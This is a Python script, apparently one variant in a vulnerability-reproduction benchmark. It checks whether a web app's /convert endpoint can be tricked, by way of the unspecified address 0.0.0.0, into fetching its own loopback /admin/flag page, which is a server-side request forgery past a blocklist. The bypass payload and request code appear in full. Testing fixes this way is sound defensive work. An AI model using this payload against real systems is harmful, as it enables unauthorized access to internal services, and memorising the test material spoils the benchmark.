"""Variant (tag: ssrf): reach the loopback admin asset via the UNSPECIFIED address 0.0.0.0.

Distinct bypass family: ``0.0.0.0`` is not the loopback literal and not a name, but on Linux
a client connection to ``0.0.0.0`` is delivered to the local host, so the app reaches its own
``/admin/flag`` and the request still arrives from ``127.0.0.1``. A blocklist that only knows
``127.0.0.1``/``localhost`` misses the unspecified address entirely. The reference fix rejects
it because ``0.0.0.0`` is a non-public (unspecified) address.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

ssrf_url = "http://0.0.0.0/admin/flag"


def convert(url: str) -> tuple[int, str]:
    body = urllib.parse.urlencode({"url": url}).encode("utf-8")
    req = urllib.request.Request(base + "/convert", data=body, method="POST")
    try:
        resp = urllib.request.urlopen(req, timeout=20)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = convert(ssrf_url)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
